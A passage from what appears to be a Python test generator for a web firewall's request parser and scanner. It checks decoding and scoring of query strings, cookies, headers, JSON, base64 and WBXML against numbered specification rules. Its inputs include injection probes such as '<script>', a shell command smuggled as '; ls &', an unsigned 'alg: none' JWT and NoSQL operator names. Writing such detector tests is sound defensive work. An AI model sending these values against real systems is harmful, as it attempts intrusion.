        bytes(source.randrange(256) for _ in range(60)),
        bytes(source.randrange(256) for _ in range(300)),
        bytes(source.randrange(256) for _ in range(1500)),
        b"hello\x01world\x02and more text",
        b"\r\nhello\r\nworld\r\n\x01",
        b"text \xc3\xa4\xc3\xb6\xc3\xbc text",
        PNG,
        PDF,
        "select name from users",
    ]
    for text in texts:
        code = b64(text)
        for value in (
            code,
            code.rstrip("="),
            "key=" + code,
            "key==" + code,
            "data:text/plain;base64," + code,
            "a=data:image/png;base64," + code,
            "base64," + code,
            code + "!",
            code[:-1],
            code[:8] + " " + code[8:],
            code + code,
            "/" + code,
        ):
            cases.add("/?q=" + quote(value).decode())
            cases.add("/", JSON, body=json.dumps({"q": value}))
        cases.add("/" + code)
        cases.add("/?" + code)
        cases.add("/?" + quote(code).decode() + "=")
        cases.add("/", ("Cookie", "q=" + code))
        cases.add("/", ("X-Value", code))
        cases.add("/", body=code)
        cases.add("/a/" + code + "/b")
    code = quote(b64("hello <script>")).decode()
    cases.add("/?q=" + code, rule="base64: value", expect=has("url_param", "q.#base64", "hello <script>"))
    cases.add("/?q=key%3D" + code, rule="base64: name and value", expect=ends("url_param", "key"))
    cases.add("/?" + code, rule="base64: name", expect=ends("url_param", "#base64"))
    # random words that look like it
    for length in (8, 9, 12, 16, 20, 24, 32, 44, 64, 100):
        for alphabet in (
            "abcdefghijklmnopqrstuvwxyz",
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/",
            "0123456789abcdef",
            "ab",
        ):
            cases.add("/?q=" + quote("".join(source.choice(alphabet) for _ in range(length))).decode())


def content_type_rules(cases):
    for text in (
        "application/soap+xml",
        "a+XML",
        "json",
        "text",
        "text/xml",
        "application/json",
        "application/json;a=b",
        "a/json",
        "application/jsonp",
        "application/graphql",
        "text/html",
        "TEXT/HTML; charset=utf-8",
        "multipart/form-data; boundary=B",
        "multipart/form-data; boundary=C; boundary=B",
        "multipart/form-data; BOUNDARY=B",
        "multipart/mixed; boundary=B",
        "application/x-www-form-urlencoded",
        "application/vnd.ms-sync.wbxml",
        "application/octet-stream",
        "",
        ";",
        "a/b/c;d",
        "text/html;;",
        "application/json <script>",
    ):
        for body in (
            WBXML,
            "a=1&b=<script>",
            '{"a":"<script>","b":"c"}',
            multipart([("a", "1"), ("b", "<script>")]),
            "<html><body>a</body></html>",
        ):
            cases.add("/", ("Content-Type", text), body=body)
    for body in (
        WBXML,
        WBXML[:5],
        b"\3\1j\0<script>; ls & a=b",
        b"\2\1\3\5hello world <script>",
        b"\4\1j\0abc",
        b"\1\0\0\0",
    ):
        cases.add("/", body=body)
        cases.add("/", ("Content-Type", "application/vnd.ms-sync.wbxml"), body=body)
        cases.add("/", ("Content-Type", "application/vnd.ms-sync.wbxml"), body=raw("text ") + body)


def scanner_rules(cases):
    for name, value, rule, expect in (
        ("%3Cscript%3E", "1", "odd name", scans("url_param", "name", "value")),
        ("Page%zz", "1", "bad encoding", scans("url_param", "name", "value")),
        ("Page", "1", "name in upper case", scans("url_param", "name", "value")),
        ("page", "1", "usual name", scans("url_param", "value")),
        ("%3Cscript%3E", "%3Cscript%3E", "name and value", scans("url_param", "name", "value")),
        ("%3Cscript%3E", "", "name without a value", scans("url_param", "name", "value")),
    ):
        cases.add("/?" + name + "=" + value, rule=rule, expect=expect)
        cases.add("/", ("Cookie", name + "=" + value))
        cases.add("/", FORM, body=name + "=" + value + "&a=1")
        cases.add("/", ("Referer", "https://example.com/?" + name + "=" + value))
    for text in FINDINGS:
        cases.add("/?" + quote(text).decode() + "=1")
        cases.add("/?" + quote(text).decode() + "=" + quote(FINDINGS[6]).decode())
        cases.add("/", FORM, body=quote(text) + b"=1&a=2")
    marker = "08a80340-06d3-11ea-9f87-0242ac11000f"
    cases.add("/?q=" + marker, rule="entity marker", expect=has("url_param", "q", marker, kind="fixed"))
    cases.add("/", JSON, body='{"a":"%s"}' % marker)
    csp = {
        "blocked-uri": "https://example.com/<script>",
        "script-sample": "alert(1)",
        "original-policy": "default-src 'self'; report-uri /a",
        "document-uri": "https://example.com/<script>",
    }
    report = json.dumps({"csp-report": csp})
    cases.add(
        "/",
        ("Content-Type", "application/csp-report"),
        body=report,
        rule="CSP report",
        expect=lambda answer: any(
            scan["scored"] and scan["scored"]["ignored"] for value in answer["values"] for scan in value["scans"]
        ),
    )
    cases.add("/", JSON, body=json.dumps({"csp-report": dict(csp, **{"original-policy": "<script>alert(1)</script>"})}))
    for name in ("jql", "description", "cql", "currentJql"):
        for text in FINDINGS[:12]:
            cases.add("/?" + name + "=" + quote(text).decode())
    # several findings: the best one, and the first of two equal ones
    first, second = quote(FINDINGS[1]).decode(), quote(FINDINGS[6]).decode()
    for one, two in ((first, second), (second, first), (first, first)):
        cases.add("/?a=" + one + "&b=" + two)
        cases.add("/?a=select", ("X-Note", "union"), FORM, body="c=" + one + "&d=" + two)
        cases.add("/", FORM, body="c=" + one + "&d=" + two)
    # findings that do not block at each level
    for text in (
        "select",
        "union",
        "../a",
        "'",
        '"',
        "<b",
        "$(",
        "id=1 or",
        "a'b",
        "/etc/",
        ".git",
        "%00",
        "{{",
        "exec",
    ):
        cases.add("/?a=" + quote(text).decode())
        cases.add("/", JSON, body=json.dumps({"a": text}))


# More rows of the same tables, one request for each. The rules start with the section of the description.


def of_query(cases, value, rule, *pairs, name="q"):
    cases.add(b"/?" + quote(name) + b"=" + quote(value), rule=rule, expect=exactly("url_param", *pairs))


def of_cookie(cases, value, rule, *pairs):
    cases.add("/", ("Cookie", raw(value)), rule=rule, expect=exactly("cookie", *pairs))


def of_body(cases, value, rule, *pairs, head=()):
    cases.add("/", *head, body=value, rule=rule, expect=exactly("body", *pairs))


def in_parts(data, size=60000):
    return [data[start : start + size] for start in range(0, len(data), size)]


def scans_of(location, *kinds):
    """The scans of all values of this place, "nv" for name and value, "v" for the value only."""
    return lambda answer: (
        [[scan["of"][0] for scan in record["scans"]] for record, where, *_ in values(answer) if where == location]
        == [list(kind) for kind in kinds]
    )


def scored(answer, location):
    return [
        scan["scored"]
        for record, where, *_ in values(answer)
        for scan in record["scans"]
        if where == location and scan["scored"]
    ]


def split_kinds(*kinds):
    return lambda answer: (
        [record["split"] for record, where, *_ in values(answer) if where == "url_param"] == list(kinds)
    )


def negate(test):
    return lambda answer: not test(answer)


def uri_table(cases):
    for uri, rule, expect in (
        ("/a;b=1;c=2&d=3", "5.1: ; before &", exactly("url_param", ("b", "1"), ("c", "2&d=3"))),
        ("/a;b=1&c=2;d=3", "5.1: & before ;", exactly("url_param", ("b", "1"), ("c.sem", "2"), ("c.sem", "d=3"))),
        ("/a;b;c=1", "5.1: two ;", every(has("url", "", "/a;b;c=1"), hasnt("url_param"))),
        ("/a;=1", "5.1: ; and an empty name", every(exactly("url", ("", "/a")), exactly("url_param", ("", "1")))),
        ("/a+b/%3Cscript%3E", "5.2: + stays", has("url", "url", "a+b", rescan=True)),
        ("/a/%3Cscript%3E", "5.2: escapes of the path", has("url", "url", "<script>", rescan=True, depth=0)),
        ('/a"/%3Cscript%3E', "5.2: escapes of the parts", has("url", "url", "<script>", rescan=True, depth=1)),
        ("/a?b=%C1%9C&c=%41", "5.3: %C1", has("url_param", "c", "A", depth=1)),
        ("/a?b=%41&c=%4", "6.4: a cut escape", has("url_param", "b", "A", depth=0)),
        ("/a?b=%41&c=|", "6.4: a byte that needs an escape", has("url_param", "b", "A", depth=1)),
        ("/a?b=%%41&c=1", "6.4: %%", has("url_param", "c", "1")),
        ("/a?b=%%41x&c=1", "6.4: %% and more", exactly("url_param", ("b", "%Ax"), ("c", "1"))),
        ("/a?b=%%zz&c=%41", "6.4: %% and a wrong digit", exactly("url_param", ("b", "%%zz"), ("c", "A"))),
    ):
        cases.add(uri, rule=rule, expect=expect)
    base = b"https://example.com/a"
    cases.add(
        "/",
        ("Referer", base + b"\0?b=1"),
        rule="5.1: NUL before ?",
        expect=every(has("referer", "", base + b"\0?b=1"), hasnt("referer_param")),
    )
    cases.add(
        "/",
        ("Referer", base + b"?\0b=1"),
        rule="5.3: NUL after ?",
        expect=every(exactly("referer", ("", base)), hasnt("referer_param")),
    )
    cases.add(
        "/?q=" + quote(FINDINGS[1]).decode(),
        ("Referer", "https://example.com/a#b"),
        rule="5.2: a finding of another place",
        expect=every(whole, best(location="url_param")),
    )
    cases.add(
        "/?q=a%23b",
        ("Referer", "https://example.com/@/&"),
        rule="5.2: referer, finding in no part",
        expect=every(rescanned(False), lambda answer: bool(scored(answer, "url_param"))),
    )


def header_table(cases):
    cases.add(
        "/",
        ("B", "2"),
        ("a", "1"),
        ("C", "3"),
        ("a", "4"),
        ("D", "5"),
        rule="6: order",
        expect=exactly("header", ("a", "4"), ("b", "2"), ("c", "3"), ("d", "5")),
    )
    cases.add("/", ("X<b>", ""), rule="6.1: name only", expect=exactly("header", ("x<b>", "x<b>")))
    cases.add(
        "/", ("X<b>", "1"), rule="6.1: name and value", expect=exactly("header", ("x<b>", "x<b>"), ("x<b>", "1"))
    )
    of_cookie(cases, "a=b+c", "6.2: + in a cookie", ("a", "b+c"))
    cases.add(
        "/",
        ("Referer", "http://example.com:8080/a"),
        rule="6.2: the whole referer",
        expect=exactly("referer", ("", "http://example.com:8080/a")),
    )

    def token(prefix, head):
        return "Authorization", prefix + b64(head).rstrip("=") + "." + b64('{"a":1}').rstrip("=") + "."

    for spaces in range(3):
        for prefix in ("Bearer ", "BEARER "):
            cases.add(
                "/",
                token(prefix, '{"alg":"none"' + " " * spaces + "}"),
                rule="6.3: %s, %d spaces" % (prefix, spaces),
                expect=best("jwt", score=9, attack_types=["JWT"], param=b64("authorization")),
            )
    cases.add("/", token("Bearer ", '{"alg":"none1"}'), rule="6.3: other algorithm", expect=hasnt("header"))
    cases.add(
        "/",
        ("Authorization", "Bearer abcde.a.b"),
        rule="6.3: no base64",
        expect=has("header", "authorization", "Bearer abcde.a.b"),
    )
    cases.add(
        "/?a=<script>",
        token("Bearer ", '{"alg":"none"}'),
        rule="6.3: score after a finding",
        expect=lambda answer: answer["best"]["head"]["score"] == scored(answer, "url_param")[0]["score"] != 9,
    )


def name_table(cases):
    # 7.1
    for length, kept in ((65535, 65535), (65536, 59992), (70000, 59992)):
        cases.add(
            "/",
            body=in_parts("b=2&c=3&" + "n" * length + "=1&d=4"),
            rule="7.1: name of %d bytes" % length,
            expect=sizes("body", (1, 1), (1, 1), (kept, 1), (1, 1)),
        )
    text = "b=2&c=3&" + "n" * 81000 + "=1&d=4"
    cases.add(
        "/",
        body=[text[:60000], text[60000:80000], text[80000:]],
        rule="7.1: a shorter piece of a name",
        expect=sizes("body", (1, 1), (1, 1), (59992 + 1008, 1), (1, 1)),
    )
    cases.add(
        "/",
        body=in_parts('{"b":2,"' + "n" * 70000 + '":1,"d":4}'),
        rule="7.1: name in JSON",
        expect=sizes("body", (1, 1), (70000, 1), (1, 1)),
    )
    for length, rest in ((16383, ()), (16384, ((1, 0),))):
        cases.add(
            "/",
            body="a=" + "x" * length + "&b=1",
            rule="7.1: value of %d bytes" % length,
            expect=sizes("body", (1, length), *rest, (1, 1)),
        )
    cases.add(
        "/", body=in_parts('{"a":"' + "x" * 70000 + '"}'), rule="7.1: value in JSON", expect=sizes("body", (1, 70000))
    )

    # 7.2
    of_body(cases, '{"":{"a":1},"b":{"":2}}', "7.2: empty names", (".a", "1"), ("b", "2"))
    of_body(cases, '{"a":{"":{"b":1}},"c":2}', "7.2: an empty name between", ("a.b", "1"), ("c", "2"))
    of_body(
        cases,
        '{"a.b":"x=1&y=2","c":{"d":3}}',
        "7.2: names with dots",
        ("a.b.x", "1"),
        ("a.b.y", "2"),
        ("c.d", "3"),
    )
    of_query(cases, "1", "7.2: name with NUL", ("a\0b", "1"), name="a\0b")
    long = "k" * 600
    cases.add(
        "/",
        body='{"%s":{"%s":1},"c":2}' % (long, long),
        rule="7.2: long names",
        expect=sizes("body", (1201, 1), (1, 1)),
    )


def value_table(cases):
    def deep(count):
        value = "<script>"
        for _ in range(count):
            value = json.dumps({"a": value})
        return value

    script = "hello <script>"
    code = b64(script)

    # 7.4
    of_body(cases, deep(6), "7.4 step 2: 6 layers", ("a.a.a.a.a.a", "<script>"))
    of_body(cases, deep(7), "7.4 step 2: 7 layers", ("a.a.a.a.a.a.a", "<script>"))
    of_body(cases, deep(8), "7.4 step 2: 8 layers", ("a.a.a.a.a.a.a", '{"a": "<script>"}'))
    of_body(cases, '{"":"","a":1}', "7.4 step 4", ("a", "1"))
    of_body(cases, '{"temperature":"5"}', "7.4 step 6", ("temperature", "5"))
    of_body(cases, '{"temperature":"7.5"}', "7.4 step 6: fraction", ("temperature", "7.5"))
    of_body(cases, '{"%s":"a;b"}' % CSRF, "7.4 step 7: body", (CSRF, "a;b"))
    of_body(
        cases,
        '{"a":{"%s":"a;b"}}' % CSRF,
        "7.4 step 7: part of a name",
        ("a." + CSRF + ".sem", "a"),
        ("a." + CSRF + ".sem", "b"),
    )
    of_cookie(
        cases, "%s=a|b; c=a|b" % CSRF, "7.4 step 7: cookie", (CSRF, "a|b"), ("c.pipe", "a"), ("c.pipe", "b")
    )
    cases.add("/" + code, rule="7.4 step 9a", expect=has("url", "#base64", "/" + script))
    cases.add("/key=" + code, rule="7.4 step 9a: name and value", expect=has("url", "/key", script))
    name = b64(script + "!")
    for end in ("", "="):
        cases.add(
            "/?" + name + end, rule="7.4 step 9b" + end, expect=exactly("url_param", (name + ".#base64", script + "!"))
        )
    of_query(cases, "", "7.4 step 9b: no value", ("q", "q"))
    cases.add(
        "/",
        ("Referer", "https://example.com/?" + name),
        rule="7.4 step 9b: referer",
        expect=exactly("referer_param", (name + ".#base64", script + "!")),
    )
    of_body(cases, name + "=&b=1", "7.4 step 9b: body", (name, ""), ("b", "1"), head=(FORM,))
    of_query(cases, "key=" + code, "7.4 step 9e", ("q.key", script))
    of_cookie(cases, 'q=%7b"a":"b+c"%7d', "7.4 step 14", ("q.a", "b c"))
    of_cookie(cases, "q=%7b%22a%22:%22b+c%22%7d", "7.4 step 14: not needed", ("q.a", "b+c"))
    for name in ("filter[$ne]", "a{$b}", "a($b)", "a [ $b ]"):
        of_query(cases, "1", "7.4 step 15: " + name, (name, name + "=1"), name=name)
    of_query(cases, "1", "7.4 step 15: not closed", ("a[$b", "1"), name="a[$b")
    of_body(cases, '{"filter[$ne]":"1"}', "7.4 step 15: JSON", ("filter[$ne]", "filter[$ne]=1"))
    of_body(cases, '{"a":"b","c":', "7.4 step 16: error", ("a", "b"), ("", '{"a":"b","c":'))
    long = "a=1&b=2&c=" + "x" * 100000
    cases.add(
        "/",
        boundary(),
        body=in_parts(long),
        rule="7.4 step 17: long body",
        expect=sizes("body", (0, 60000), (0, 40010)),
    )
    text = multipart([("a", "x" * 60000 + "a=1&b=2&c=3")], end=False)
    cases.add(
        "/",
        boundary(),
        body=in_parts(text),
        rule="7.4 step 17: a later part",
        expect=sizes("body", (1, 60000 - text.index(b"xx")), (0, len(text) - 60000)),
    )
    cases.add("/a|b", rule="7.4 step 19: path", expect=has("url", "", "/a|b"))
    of_query(cases, "a|b", "7.4 step 19: |", ("q.pipe", "a"), ("q.pipe", "b"))
    of_query(cases, "a;b|c", "7.4 step 19: ; and |", ("q", "a;b|c"))
    of_query(cases, "a=b;c.d", "7.4 step 19: ;", ("q.sem", "a=b"), ("q.sem", "c.d"))

    # 7.6. These bytes choose other decoders: % & < " { } [ = ; |
    others = [chr(byte) for byte in range(33, 127) if chr(byte) not in '%&<"{}[=;|']
    words = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"

    def parted(kind, allowed):
        def test(answer):
            names = {name for _, where, name, _ in values(answer) if where == "body"}
            return names == {raw("c%02x%s" % (ord(text), "." + kind if text in allowed else "")) for text in others}

        return test

    for kind, separator, allowed in (("sem", ";", words + ".-_,()"), ("pipe", "|", words + ":?.-_,]/()+")):
        cases.add(
            "/",
            JSON,
            body=json.dumps({"c%02x" % ord(text): "a" + text + "b" + separator + "c" for text in others}),
            rule="7.6: bytes of a list, " + kind,
            expect=parted(kind, allowed),
        )
    for text, expected in (
        ("a\0b\0c\0", "abc"),
        ("a\0b\0", None),
        ("\0a\0b\0c", "abc"),
        ("a\0b\0c\0d", None),
        ("ab\0\0c\0d\0e\0", None),
    ):
        of_cookie(cases, b"q=" + quote(text), "7.6: UTF-16 " + repr(text), ("q", expected or text))
    of_query(cases, "a&#59;b", "7.6: entity ;", ("q.sem", "a"), ("q.sem", "59"), ("q.sem", "b"))
    of_query(cases, "a&#124;b", "7.6: entity |", ("q" + ".pipe" * 7, "a&#124;b"))

    # 7.8
    for encoding, mark in (
        ("utf-16-le", b""),
        ("utf-16-be", b""),
        ("utf-16-le", b"\xff\xfe"),
        ("utf-16-be", b"\xfe\xff"),
    ):
        data = mark + "hello world".encode(encoding)
        of_cookie(cases, b"q=" + quote(data), "7.8: %s, %d" % (encoding, len(mark)), ("q", "hello world"))
        of_body(cases, data, "7.8: body, %s, %d" % (encoding, len(mark)), ("text", "hello world"))
    # as on amd64
    of_cookie(
        cases,
        b"q=" + quote("\u4e2d\U0001f600h\xe4llo wo".encode("utf-16-le")),
        "7.8: other letters",
        ("q", b"\xe4\xb8\xad\xfd\xa0\xbd\xfd\xb8\x80h\xff\xbf\xa4llo wo"),
    )

    # 7.10
    for text, kind, expected in (
        (";", "sem", ()),
        ("|", "pipe", ()),
        ("a;", "sem", "a"),
        (";a", "sem", "a"),
        ("a;;b", "sem", "ab"),
        ("a|", "pipe", "a"),
        ("|a", "pipe", "a"),
        ("a||b", "pipe", "ab"),
        ("a b|c d", "pipe", ("a b", "c d")),
        ("a%b;c", "sem", None),
    ):
        pairs = [("q", text)] if expected is None else [("q." + kind, part) for part in expected]
        of_query(cases, text, "7.10: " + text, *pairs)
    cases.add("/?q=a|b|c", rule="7.10: place in the list |", expect=split_kinds(None, "pipe", "pipe"))
    cases.add("/?q=a%3Bb", rule="7.10: place in the list ;", expect=split_kinds(None, "sem"))

    # 7.11
    for text, *pairs in (
        ('a={"b":1}', ("q", 'a={"b":1}')),
        ('a={"b":12}', ("q.a.b", "12")),
        ('a=[{"b":12}]', ("q.a.b", "12")),
        ('a=["b"]', ("q.a", "b")),
        ('a=["b","c"', ("q.a", "b"), ("q.a", "c"), ("q.a", '["b","c"')),
        ('a={"b":"c","d":', ("q.a.b", "c"), ("q.a", '{"b":"c","d":')),
        ('a b={"c":12}', ("q", 'a b={"c":12}')),
        ('a={"b":"c+d","e":1}', ("q.a.b", "c+d"), ("q.a.e", "1")),
    ):
        of_query(cases, text, "7.11: " + text, *pairs)


# Texts for each line of the table in 7.7 that judges what was decoded. Mostly random bytes.
JUDGED = {
    1: "RG5lNA==",
    2: "R2lnSGosXytBbEEv",
    3: "RGNpWTVQRTYwSlFvSGFIaitNMVFyyTVjJGFZUjpqTYeMVkp57UIjejF4N2I0ZGY6OWkyYEMpR1ZEQm1HSCxeN2kxMU1CUmd6QiN4"
    "QCQobGdedXJvYHa0Lttf",
    4: "XlpGI0drdTF3YyxuN2ZBZWdt",
    5: "bvdIOfhZv7eu",
    6: "kfyfnKLwr6m2m5Keopf936Omyri8",
    7: "+sj1sqnF95GIwJbIs/T2vbuszvzQyaLWw5y0t+iDkJrrsvnKhf2kwsTdgd+H",
    8: "ruJI25Wk",
    9: "vPSthJWJn/T20ofipu25lf2j",
}


def base64_table(cases):
    for line, code in JUDGED.items():
        data = base64.b64decode(code)
        same = ("q", code)
        empty = [("q.#base64", "")]
        pairs = {2: [("q.#base64", data)], 4: [("q.#base64", data), same], 7: empty, 9: empty}
        of_query(cases, code, "7.7: line %d" % line, *pairs.get(line, [same]))
        named = ("q", "key=" + code)
        pairs = {2: [("q.key", data)], 4: [("q.#base64", data), named]}
        of_query(cases, "key=" + code, "7.7: line %d with a name" % line, *pairs.get(line, [named]))
        prefixed = "data:text/plain;base64," + code
        pair = ("q", prefixed) if line in (1, 5, 8) else ("q.#base64", "" if line == 9 else data)
        of_query(cases, prefixed, "7.7: line %d with a prefix" % line, pair)
    text = "hello <script>"
    code = b64(text)
    for value, *pairs in (
        ("aGVsbG8", ("q", "aGVsbG8")),
        ("key= " + code, ("q.key", text)),
        ("key==" + code, ("q", "key==" + code)),
        ("key=", ("q", "key=")),
        ("base64,!" + code, ("q", "base64,!" + code)),
        ("!" + code, ("q", "!" + code)),
        (code.rstrip("="), ("q.#base64", text)),
        (code + "A", ("q", code + "A")),
        (code + "==", ("q", code + "==")),
        ("A" * 13, ("q", "A" * 13)),
    ):
        of_query(cases, value, "7.7: " + value, *pairs)


def decoder_table(cases):
    """7.5, and the tests of 7.12 and 7.15 that it uses."""
    of_body(cases, '"{\\"a\\":1}"', "7.5 row 1: a number", ("", '"{\\"a\\":1}"'))
    of_body(cases, '{"b":{"sensor_data":"1,2"}}', "7.5 row 2: deeper", ("b.sensor_data", "1,2"))
    graphql = '{ user(id: "1<script>") { name } }'
    query = "/?query=" + quote(graphql).decode()
    head = ("Content-Type", "application/graphql")
    cases.add(
        "/",
        ("Referer", "https://example.com" + query),
        rule="7.5 row 7: referer",
        expect=has("referer_param", "query.id", "1<script>"),
    )
    of_query(cases, graphql, "7.5 row 7: other name", ("other", graphql), name="other")
    of_body(cases, graphql, "7.5 row 7: no type", ("", graphql))
    of_body(cases, '{"a":1}', "7.5 row 7: JSON", ("a", "1"), head=(head,))
    of_body(cases, json.dumps({"other": graphql}), "7.5 row 7: other name in JSON", ("other", graphql), head=(JSON,))
    of_query(cases, "{a=b|c", "7.5 row 8: no :", ("q", "{a=b|c"))
    of_query(cases, '[%22a%22,"b"]', '7.5 row 9: with "', ("q", '[%22a%22,"b"]'))
    of_body(cases, "<x/>", "7.5 row 11: 4 bytes", ("", "<x/>"))
    of_body(cases, "<note/>", "7.5 row 11: empty", ("note", ""))
    text = "<note>a</note>"
    cases.add(
        "/",
        ("Referer", "https://example.com/?q=" + text),
        rule="7.5 row 11: referer",
        expect=exactly("referer_param", ("q", text)),
    )
    of_cookie(cases, "q=" + text, "7.5 row 11: cookie", ("q.note", "a"))
    cases.add("/", ("X-Note", text), rule="7.5 row 11: header", expect=exactly("header", ("x-note.note", "a")))
    of_body(cases, '{"a":"b"}', "7.5 row 12: after JSON", ("a", "b"), head=(boundary(),))
    of_body(cases, text, "7.5 row 12: after XML", ("note", "a"), head=(boundary(),))
    of_body(cases, gzip("hello"), "7.5 row 12: after gzip", ("gzip", "hello"), head=(boundary(),))
    of_body(
        cases,
        multipart([("a", PNG), ("b", PDF), ("c", BINARY), ("d", '{"e":"f"}')]),
        "7.5 rows 13 to 15: parts",
        ("a.BinaryFileSkip", ""),
        ("b.PDF", ""),
        ("c.text", "some readable textmore readable text here"),
        ("d.e", "f"),
        head=(boundary(),),
    )
    of_body(cases, json.dumps({"a": BINARY.decode("latin-1")}), "7.5 row 15: deeper", ("a", BINARY))
    pairs = "first=1&second=2&third=3"
    of_body(cases, b"\0\1" + raw(pairs) + b"\0\3", "7.5 row 24: in binary data", ("text", pairs))
    of_query(cases, "a/b=1+2&c=%41", "7.5 row 24: +", ("q.a/b", "1 2"), ("q.c", "A"))
    of_query(cases, "a/b=%c0%41&c=2", "7.5 row 24: %c0", ("q", "a/b=%c0%41&c=2"))
    of_query(cases, "a/b=<&c=2", "7.5 row 26: with <", ("q.a/b", "<"), ("q.c", "2"))
    of_query(cases, "a=1 2&b=3", "7.5 row 26: space", ("q", "a=1 2&b=3"))
    of_cookie(cases, "q=a=1 2&b=3", "7.5 row 26: space in a cookie", ("q.a", "1 2"), ("q.b", "3"))
    of_query(cases, "%C1", "7.5 row 27: %C1", ("q", "%C1"))

    # 7.12
    of_body(cases, "a\0b", "7.12: one NUL", ("", "a\0b"))
    of_body(cases, "%PDF", "7.12: short PDF", ("text", ""))
    for magic in (b"PK\3\4", b"FORM\0", b"PACK", b"RIFF", b"GIF87a", b"GIF89a", b"\xff\xd8\xff"):
        cases.add("/", body=magic + b" and a text", rule="7.12: %r" % magic, expect=has("body", "text"))
        cases.add("/", body=b"x" + magic + b" and a text", rule="7.12: later %r" % magic, expect=hasnt("body", "text"))
    of_body(cases, b"x" * 50 + PNG, "7.12: PNG at 50", ("BinaryFileSkip", ""))
    cases.add("/", body=b"x" * 64 + PNG, rule="7.12: PNG at 64", expect=hasnt("body", "BinaryFileSkip"))

    def number(value):
        """With 7 bits in each byte."""
        data = bytes([value & 127])
        while value := value >> 7:
            data = bytes([128 | value & 127]) + data
        return data

    def filters(is_wbxml):
        """The keyword ";" is left out in WBXML."""
        return lambda answer: (
            any(b64(";") in scan["filtered"] for scan in scored(answer, "body")) == is_wbxml
            and bool(scored(answer, "body"))
        )

    tail = b"<script> ; ls a"
    known = (0, *range(3, 13), 17, 106, 1000, 1015, 2026)
    for charset in (*range(19), 105, 106, 107, 999, 1000, 1001, 1014, 1015, 1016, 2025, 2026, 2027):
        cases.add(
            "/",
            body=b"\3\1" + number(charset) + b"\2" + tail,
            rule="7.12: charset %d" % charset,
            expect=filters(charset in known),
        )
    for start, is_wbxml in (
        (b"\0\1j\2", False),
        (b"\1\1j\2", True),
        (b"\2\1j\2", True),
        (b"\4\1j\2", False),
        (b"\3\1j\x0f", True),
        (b"\3\1j\x10", False),
        (b"\3\x81\x80\x80\x80\1j\2", True),
        (b"\3\x81\x80\x80\x80\x80\1j\2", False),
    ):
        cases.add("/", body=start + tail, rule="7.12: WBXML %r" % start, expect=filters(is_wbxml))
    declared = ("Content-Type", "application/vnd.ms-sync.wbxml")
    cases.add("/", declared, body=tail, rule="9.3 step 4: type", expect=filters(True))
    cases.add("/", body=tail, rule="9.3 step 4: no type", expect=filters(False))
    cases.add("/", declared, body=json.dumps({"a": tail.decode()}), rule="9.3 step 4: deeper", expect=filters(False))

    # 7.15
    for text, *pairs in (
        ("/a.b_c-d?x=1", ("q.x", "1")),
        ("/a?x=1&y=2", ("q.x", "1"), ("q.y", "2")),
        ("/a/b:?x=1", ("q.x", "1")),
        ("/?x=1", ("q.x", "1")),
        ("https://a@b:80/c?x=1", ("q.x", "1")),
        ("http://a?x=1", ("q", "http://a?x=1")),
        ("http://a+b/c?x=1", ("q", "http://a+b/c?x=1")),
        ("http://a/?",),
        ("ftp://a/b?x=1", ("q", "ftp://a/b?x=1")),
        ("a/b?x=1", ("q", "a/b?x=1")),
        ("/a?u=http://b/c", ("q", "/a?u=http://b/c")),
        ("/a?u=http://b/c?x=1", ("q.x", "1")),
        ("/a/b?u=http://b/c", ("q.u", "http://b/c")),
        ("/a?x", ("q", "/a?x")),
        ("/a<?x=1", ("q", "/a<?x=1")),
    ):
        of_query(cases, text, "7.15: " + text, *pairs)


# The states of the test for JSON: a text that leads to the state, what can follow, and what cannot. The value "v" is
# only reported if the text is taken for JSON, also if the decoder finds an error later.
JSON_STATES = (
    (
        "COMMA",
        '["v",',
        ("{", "[", "1", "-1", " ", '"', "true", "false", "null", "t"),
        (",", "]", "}", ":", "x", "-x", "trux"),
    ),
    ("ARR", '["v",[', ("{", "[", "]", "1", "-1", " ", '"', "null"), (",", ":", "}x", "x")),
    ("OBJ", '["v",{', ("}", '"', " "), (",", "]", "1", "x", "{")),
    ("OBJ_END", '["v",{}', (" ", ",", "]", "[", "{"), ("}", '"', "1", "x", ":")),
    ("ARR_END", '["v",[]', (" ", ",", "]", "[", "{"), ("]]", '"', "1", "x", ":")),
    (
        "NUM",
        '["v",1',
        ("2", ".5", ".", "e", "e05", "E05", "e+5]", "e-5]", " ", ",", "]"),
        (".x", ".]", "ex", "e+", "e+x", "e5", "E5]", "x", '"', "}", "-"),
    ),
    ("NUM_END", '["v",1 ', (" ", ",", "]"), ("1", ".", "x", "}")),
    ("minus", '["v",-', ("", "1"), ("-", ".", "x", "]")),
    ("STR", '["v","', ("", '"', "x", '\\"x', "%22", '\\\\"'), ('"x', '\\\\"x')),
    ("STR_END", '["v","a"', (" ", ",", "]", ":"), ("x", '"', "}", "1", "{")),
    ("WORD", '["v",true', (" ", ",", "]"), ("x", "1", '"', "}")),
    ("COLON", '["v","a":', ("{", "[", "1", "-1", " ", '"', "true", "]"), (",", "}", ":", "x")),
    ("NAME", '["v",{"a', ("", '"', '\\"'), ('"x', '",', '"}', '" x')),
    ("NAME_END", '["v",{"a"', (" ", ":", ": 1"), (",", "}", '"', "1")),
    ("number of }", '{"k":"v","n":1', ("", "}"), ("}}", "]]")),
    ("16 bytes", '["v","0123456', ("", "789012", '789"x', "]x"), ('"x',)),
)


def json_table(cases):
    """7.13"""
    for state, start, good, bad in JSON_STATES:
        for end in good + bad:
            found = has("url_param", "q.k" if start.startswith("{") else "q", "v")
            cases.add(
                b"/?q=" + quote(start + end),
                rule="7.13 %s: %s" % (state, end),
                expect=found if end in good else exactly("url_param", ("q", start + end)),
            )
    for text, value in (
        ("[-1]", "-1"),
        ("[1.5]", "1.5"),
        ("[-1.5e05]", "-1.5e05"),
        ("[1e+05]", "1e+05"),
        ("[1e5]", None),
        ("[1.a]", None),
        ("[1.", None),
        ("[1e", None),
        ("[1e5", None),
        ("[-", None),
        (" [1]", None),
        ("[", None),
        ("{", None),
    ):
        of_query(cases, text, "7.13: " + text, ("q", value or text))
    of_body(cases, '["v",\0"w"]', "7.13: NUL", ("", "v"), ("", '["v",\0"w"]'))


HTML_TAGS = """
    a abbr acronym address applet embed object area article aside audio b base basefont bdi bdo big blockquote body br
    button canvas caption center cite code col colgroup datalist dd del details dfn dialog dir ul div dl dt em fieldset
    figcaption figure font footer form frame frameset h1 h2 h3 h4 h5 h6 head header hr html i iframe img input ins kbd
    keygen label legend li link main map mark menu menuitem meta meter nav noframes noscript ol optgroup option output p
